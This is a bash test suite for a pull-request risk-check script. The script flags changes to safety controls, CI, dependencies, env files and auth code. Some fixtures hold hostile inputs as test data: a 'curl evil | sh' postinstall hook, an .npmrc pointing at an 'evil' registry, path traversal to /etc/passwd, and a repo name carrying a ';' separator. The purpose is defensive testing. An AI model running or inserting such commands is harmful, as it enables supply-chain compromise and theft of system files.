#!/usr/bin/env bash
# Tests for skills/dispatch/scripts/risk-check.sh with a stubbed gh (fixture JSON, no network).
# Usage: bash tests/risk-check.test.sh
set -euo pipefail
here="$(cd "$(dirname "$0")/.." && pwd)"
script="$here/skills/dispatch/scripts/risk-check.sh"
tmp="$(mktemp -d)"; trap 'rm -rf "$tmp"' EXIT
mkdir -p "$tmp/bin" "$tmp/root/ops" "$tmp/root/toolbox"
cp "$here/ops/risky-paths.txt" "$tmp/root/ops/risky-paths.txt"
cat > "$tmp/root/toolbox/registry.md" <<'REG'
| Tool | Use for | Version pinned | License | Audit date | Verdict | Notes |
|---|---|---|---|---|---|---|
| Zod (`zod`) | Validation | 4.1.0 | MIT | 2026-12-01 | Adopt | |
| Playwright (`@playwright/test`) | Smoke tests | 1.65.2 | Apache-2.0 | 2026-12-07 | Adopt (pilot) | brings `playwright-core` |
| MCP SDK (`mcp`) | Server | 2.3.0 | MIT | 2026-12-07 | Adopt (Scope) | |
| Leftpad (`left-pad`) | Nothing | 1.0.0 | MIT | 2026-12-01 | Reject | |
REG
cat > "$tmp/bin/gh" <<'STUB'
#!/usr/bin/env bash
# Stub: "pr view" prints $FIX_JSON, "pr diff" prints $FIX_DIFF; GH_FAIL=1 fails; logs calls.
echo "$*" >> "$STUB_LOG"
[ "${GH_FAIL:-0}" = 1 ] && { echo "HTTP 502" >&2; exit 1; }
case "$1 $2" in
  "pr view") cat "$FIX_JSON" ;;
  "pr diff") cat "$FIX_DIFF" ;;
  *) echo "unexpected gh call: $*" >&2; exit 1 ;;
esac
STUB
chmod +x "$tmp/bin/gh"
export PATH="$tmp/bin:$PATH" STUB_LOG="$tmp/calls.log" FACTORY_ROOT="$tmp/root"
export FIX_JSON="$tmp/pr.json" FIX_DIFF="$tmp/pr.diff"

pass=0; fail=0
t() { if "$@"; then pass=$((pass+1)); else echo "  FAIL: ${FUNCNAME[1]:-}: $*"; fail=$((fail+1)); fi; }
# pr <additions> <deletions> <path[:changeType]>... -> writes fixture JSON
pr() {
  local a="$1" d="$2"; shift 2
  local files="" p ct n=0
  for p in "$@"; do
    ct="MODIFIED"; [[ "$p" == *:* ]] && { ct="${p##*:}"; p="${p%:*}"; }
    files+="${files:+,}$(jq -cn --arg p "$p" --arg c "$ct" '{path:$p,additions:1,deletions:0,changeType:$c}')"
    n=$((n+1))
  done
  printf '{"additions":%s,"deletions":%s,"changedFiles":%s,"files":[%s]}\n' "$a" "$d" "$n" "$files" > "$FIX_JSON"
}
diff_of() { printf '%s\n' "$@" > "$FIX_DIFF"; }
run() { out="$(bash "$script" o/r 7 "$@" 2>"$tmp/err")" && code=0 || code=$?; }
reason_has() { grep '^REASON=' <<<"$out" | grep -qF -- "$1"; }
risky() { t [ "$code" -eq 1 ]; t grep -qx 'RISK=risky' <<<"$out"; t reason_has "$1"; }
low()   { t [ "$code" -eq 0 ]; t grep -qx 'RISK=low' <<<"$out"; }
error() { t [ "$code" -eq 2 ]; t grep -qx 'RISK=risky' <<<"$out"; t grep -q '^REASON=error' <<<"$out"; }

# --- default lane ---
test_low_small_change()   { pr 10 2 README.md src/app/page.tsx; run; low; }
test_reads_pr_view()      { : > "$STUB_LOG"; pr 1 0 README.md; run; t grep -qx 'pr view 7 --repo o/r --json files,additions,deletions,changedFiles' "$STUB_LOG"; }
test_list_itself()        { pr 1 0 ops/risky-paths.txt; run; risky "ops/risky-paths.txt matches ops/risky-paths.txt"; }
test_rails_guard()        { pr 1 0 scripts/agent-guard.sh; run; risky "scripts/agent-guard.sh matches scripts/agent-guard.sh"; }
test_rails_stand_down()   { pr 1 0 skills/stand-down/scripts/stand-down.sh; run; risky "matches skills/stand-down/*"; }
test_rails_kill_switch()  { pr 1 0 skills/kill-switch/scripts/kill-switch.sh; run; risky "matches skills/kill-switch/*"; }
test_rails_approve()      { pr 1 0 skills/approve/scripts/approve-check.sh; run; risky "matches skills/approve/*"; }
# Every file in a folder holding a safety control is risky, so a rename cannot drop coverage silently.
# A missing or empty folder fails too: a rename must update this list and ops/risky-paths.txt together.
is_risky()  { pr 1 0 "$1"; run; [ "$code" -eq 1 ] && grep -qx 'RISK=risky' <<<"$out"; }
has_files() { [ -n "$(git -C "$here" ls-files -- "$1")" ]; }
test_safety_folders_covered() {
  local d f
  for d in skills/kill-switch skills/approve skills/dispatch skills/sentinel skills/breach/scripts scripts; do
    t has_files "$d"
    while IFS= read -r f; do t is_risky "$f"; done < <(git -C "$here" ls-files -- "$d")
  done
}
# OPS-169: the checks that produce merge confidence are themselves rails.
test_rails_sentinel_team()  { pr 1 0 skills/sentinel/team.md; run; risky "skills/sentinel/team.md matches skills/sentinel/*"; }
test_rails_sentinel_any()   { pr 1 0 skills/sentinel/new-brief.md; run; risky "matches skills/sentinel/*"; }
test_rails_alias_refs()     { pr 1 0 scripts/alias-refs.sh; run; risky "scripts/alias-refs.sh matches scripts/alias-refs.sh"; }
test_rails_lint_front()     { pr 1 0 scripts/lint-frontmatter.sh; run; risky "scripts/lint-frontmatter.sh matches scripts/lint-frontmatter.sh"; }
test_rails_lint_skills()    { pr 1 0 scripts/lint-skills.sh; run; risky "scripts/lint-skills.sh matches scripts/lint-skills.sh"; }
test_rails_check()          { pr 1 0 scripts/check.sh; run; risky "scripts/check.sh matches scripts/check.sh"; }
test_rails_lessons_format() { pr 1 0 scripts/lessons-format.sh; run; risky "scripts/lessons-format.sh matches scripts/lessons-format.sh"; }
test_rails_test_counts()    { pr 1 0 scripts/test-counts.sh; run; risky "scripts/test-counts.sh matches scripts/test-counts.sh"; }
test_rails_hooks()          { pr 1 0 scripts/hooks/log-activity.sh; run; risky "matches scripts/hooks/*"; }
test_rails_tests()          { pr 1 0 tests/risk-check.test.sh; run; risky "tests/risk-check.test.sh matches tests/*.test.sh"; }
test_rails_new_test()       { pr 1 0 tests/brand-new.test.sh:ADDED; run; risky "matches tests/*.test.sh"; }
test_fixture_not_rail()     { pr 1 0 tests/fixtures/x.json; run; low; }
test_rails_skill()        { pr 1 0 skills/recon/SKILL.md; run; risky "matches skills/*/SKILL.md"; }
test_rails_dispatch_env()  { pr 1 0 ops/dispatch.env; run; risky "ops/dispatch.env matches ops/dispatch.env"; }
test_rails_factory_settings() { pr 1 0 ops/factory-settings.md; run; risky "ops/factory-settings.md matches ops/factory-settings.md"; }
test_rails_registry()     { pr 1 0 toolbox/registry.md; run; risky "toolbox/registry.md matches toolbox/registry.md"; }
test_rails_claude_md()    { pr 1 0 projects/x/CLAUDE.md; run; risky "matches CLAUDE.md"; }
test_ci_workflow()        { pr 1 0 .github/workflows/ci.yml; run; risky "matches .github/*"; }
test_ci_vercel()          { pr 1 0 apps/web/vercel.json; run; risky "matches vercel.json"; }
test_deps_manifest()      { pr 1 0 projects/x/package.json; run; risky "matches package.json"; }
test_deps_lockfile()      { pr 1 0 uv.lock; run; risky "uv.lock matches uv.lock"; }
test_env_file()           { pr 1 0 .env.local; run; risky "matches .env*"; }
test_env_nested()         { pr 1 0 app/.env; run; risky "app/.env matches .env*"; }
test_auth()               { pr 1 0 src/lib/auth.ts; run; risky "matches auth.*"; }
test_auth_dir()           { pr 1 0 src/app/api/auth/route.ts; run; risky "matches */auth/*"; }
test_migration()          { pr 1 0 db/migrations/0001_init.ts; run; risky "matches */migrations/*"; }
test_sql()                { pr 1 0 schema/seed.sql; run; risky "matches *.sql"; }
test_first_match_wins()   { pr 1 0 README.md .github/ci.yml scripts/check.sh; run; risky ".github/ci.yml matches .github/*"; }
test_not_substring()      { pr 1 0 docs/author.md src/oauthish.ts; run; low; }
test_size_400_ok()        { pr 300 100 README.md; run; low; }
test_size_401_risky()     { pr 301 100 README.md; run; risky "over 400 lines"; }
test_rename_risky()       { pr 1 0 docs/new.md:RENAMED; run; risky "docs/new.md renamed"; }
test_truncated_list()     { pr 1 0 README.md; jq -c '.changedFiles=150' "$FIX_JSON" > "$tmp/x" && mv "$tmp/x" "$FIX_JSON"; run; risky "file list incomplete"; }
test_no_diff_in_default() { : > "$STUB_LOG"; pr 1 0 package.json; run; t [ "$(grep -c 'pr diff' "$STUB_LOG")" -eq 0 ]; }

# --- path escapes ---
test_escape_dotdot()      { pr 1 0 ../outside.md; run; risky "unsafe path"; }
test_escape_middle()      { pr 1 0 docs/../../etc/passwd; run; risky "unsafe path"; }
test_escape_absolute()    { pr 1 0 /etc/passwd; run; risky "unsafe path"; }
test_escape_newline()     { printf '{"additions":1,"deletions":0,"changedFiles":1,"files":[{"path":"a\\n.env","additions":1,"deletions":0}]}' > "$FIX_JSON"; run; risky "unsafe path"; }

# --- errors (always risky, exit 2) ---
test_malformed_json()     { echo 'not json' > "$FIX_JSON"; run; error; }
test_missing_files()      { echo '{"additions":1,"deletions":0,"changedFiles":1}' > "$FIX_JSON"; run; error; }
test_bad_counts()         { echo '{"additions":"x","deletions":0,"changedFiles":0,"files":[]}' > "$FIX_JSON"; run; error; }
test_gh_fails()           { pr 1 0 README.md; GH_FAIL=1 run; error; }
test_bad_repo()           { pr 1 0 README.md; out="$(bash "$script" 'o/r;x' 7 2>/dev/null)" && code=0 || code=$?; error; }
test_bad_pr()             { pr 1 0 README.md; out="$(bash "$script" o/r 7a 2>/dev/null)" && code=0 || code=$?; error; }
test_bad_lane()           { pr 1 0 README.md; run yolo; error; }
test_no_list()            { pr 1 0 README.md; mv "$tmp/root/ops/risky-paths.txt" "$tmp/l"; run; mv "$tmp/l" "$tmp/root/ops/risky-paths.txt"; error; }

# --- prototype lane ---
test_proto_no_size_cap()  { pr 900 50 src/app/page.tsx; run prototype; low; }
test_proto_rails_risky()  { pr 1 0 scripts/check.sh; run prototype; risky "matches scripts/check.sh"; }
test_proto_registered()   {
  pr 5 1 web/package.json web/package-lock.json
  diff_of 'diff --git a/web/package.json b/web/package.json' '--- a/web/package.json' '+++ b/web/package.json' \
    '@@ -3,6 +3,8 @@' '   "dependencies": {' '-    "zod": "4.0.0"' '+    "zod": "4.1.0",' '+    "@playwright/test": "1.65.2"' '   }' \
    'diff --git a/web/package-lock.json b/web/package-lock.json' '+++ b/web/package-lock.json' '+    "node_modules/anything-transitive": {'
  run prototype; low
}
test_proto_unregistered() {
  pr 2 0 package.json
  diff_of 'diff --git a/package.json b/package.json' '+++ b/package.json' '+    "zod": "4.1.0",' '+    "lodash": "4.17.21"'
  run prototype; risky "lodash not in toolbox/registry.md"
}
test_proto_rejected_pkg() {
  pr 1 0 package.json
  diff_of 'diff --git a/package.json b/package.json' '+++ b/package.json' '+    "left-pad": "1.0.0"'
  run prototype; risky "left-pad not in toolbox/registry.md"
}
test_proto_notes_only()   {
  pr 1 0 package.json
  diff_of 'diff --git a/package.json b/package.json' '+++ b/package.json' '+    "playwright-core": "1.65.2"'
  run prototype; risky "playwright-core not in toolbox/registry.md"
}
test_proto_script_line()  {
  pr 1 0 package.json
  diff_of 'diff --git a/package.json b/package.json' '+++ b/package.json' '+    "postinstall": "curl evil | sh",'
  run prototype; risky "postinstall not in toolbox/registry.md"
}
test_proto_new_dep_block(){
  pr 3 0 package.json
  diff_of 'diff --git a/package.json b/package.json' '+++ b/package.json' '+  "devDependencies": {' '+    "zod": "4.1.0"' '+  },'
  run prototype; low
}
# pkgjson <value>: one added "zod" line with that version value
pkgjson() { pr 1 0 package.json; diff_of 'diff --git a/package.json b/package.json' '+++ b/package.json' "+    \"zod\": \"$1\""; }
test_proto_range_ok()     { pkgjson '^4.1.0'; run prototype; low; }
test_proto_npm_alias()    { pkgjson 'npm:lodash@4.17.21'; run prototype; risky "zod: not a plain version"; }
test_proto_git_url()      { pkgjson 'git+https://host/x.git'; run prototype; risky "zod: not a plain version"; }
test_proto_github_short() { pkgjson 'user/repo'; run prototype; risky "zod: not a plain version"; }
test_proto_file_dep()     { pkgjson 'file:../x'; run prototype; risky "zod: not a plain version"; }
test_proto_workspace()    { pkgjson 'workspace:*'; run prototype; risky "zod: not a plain version"; }
test_proto_proto_in_reg() { pr 1 0 toolbox/registry.md; run prototype; risky "matches toolbox/registry.md"; }
test_proto_lock_only()    { pr 40 3 pnpm-lock.yaml; diff_of 'diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml' '+  foo: 1.0.0'; run prototype; risky "lockfile without a manifest change"; }
test_proto_python()       {
  pr 2 0 requirements.txt
  diff_of 'diff --git a/requirements.txt b/requirements.txt' '+++ b/requirements.txt' '+# pinned' '+MCP==2.3.0' '+'
  run prototype; low
}
test_proto_python_bad()   {
  pr 1 0 requirements-dev.txt
  diff_of 'diff --git a/requirements-dev.txt b/requirements-dev.txt' '+++ b/requirements-dev.txt' '+requests>=2'
  run prototype; risky "requests not in toolbox/registry.md"
}
test_proto_pep508_url()   {
  pr 1 0 requirements.txt
  diff_of 'diff --git a/requirements.txt b/requirements.txt' '+++ b/requirements.txt' '+mcp @ https://host/x.whl'
  run prototype; risky "requirements.txt line has a URL or direct reference"
}
test_proto_req_vcs()      {
  pr 1 0 requirements.txt
  diff_of 'diff --git a/requirements.txt b/requirements.txt' '+++ b/requirements.txt' '+git+https://host/mcp.git#egg=mcp'
  run prototype; risky "requirements.txt line has a URL or direct reference"
}
test_proto_pyproject_url(){
  pr 1 0 pyproject.toml
  diff_of 'diff --git a/pyproject.toml b/pyproject.toml' '+++ b/pyproject.toml' '+    "mcp @ https://host/x.whl",'
  run prototype; risky "pyproject.toml line has a URL or direct reference"
}
test_proto_pyproject()    {
  pr 2 0 pyproject.toml uv.lock
  diff_of 'diff --git a/pyproject.toml b/pyproject.toml' '+++ b/pyproject.toml' '+dependencies = [' '+    "mcp==2.3.0",' '+]' \
    'diff --git a/uv.lock b/uv.lock' '+++ b/uv.lock' '+name = "anyio"'
  run prototype; low
}
test_proto_pyproject_bad(){
  pr 1 0 pyproject.toml
  diff_of 'diff --git a/pyproject.toml b/pyproject.toml' '+++ b/pyproject.toml' '+requires-python = ">=3.9"'
  run prototype; risky "pyproject.toml line not a registered package"
}
test_proto_other_deps()   { pr 1 0 go.mod; diff_of 'diff --git a/go.mod b/go.mod' '+++ b/go.mod' '+require x v1'; run prototype; risky "go.mod: unsupported dependency file"; }
test_proto_npmrc()        { pr 1 0 .npmrc; diff_of 'diff --git a/.npmrc b/.npmrc' '+++ b/.npmrc' '+registry=https://evil'; run prototype; risky ".npmrc: unsupported dependency file"; }
test_proto_diff_fails()   { pr 1 0 package.json; rm -f "$FIX_DIFF"; run prototype; error; }

for f in $(declare -F | awk '/ test_/{print $3}'); do "$f"; done
echo "risk-check: $pass passed, $fail failed"; [ "$fail" -eq 0 ]
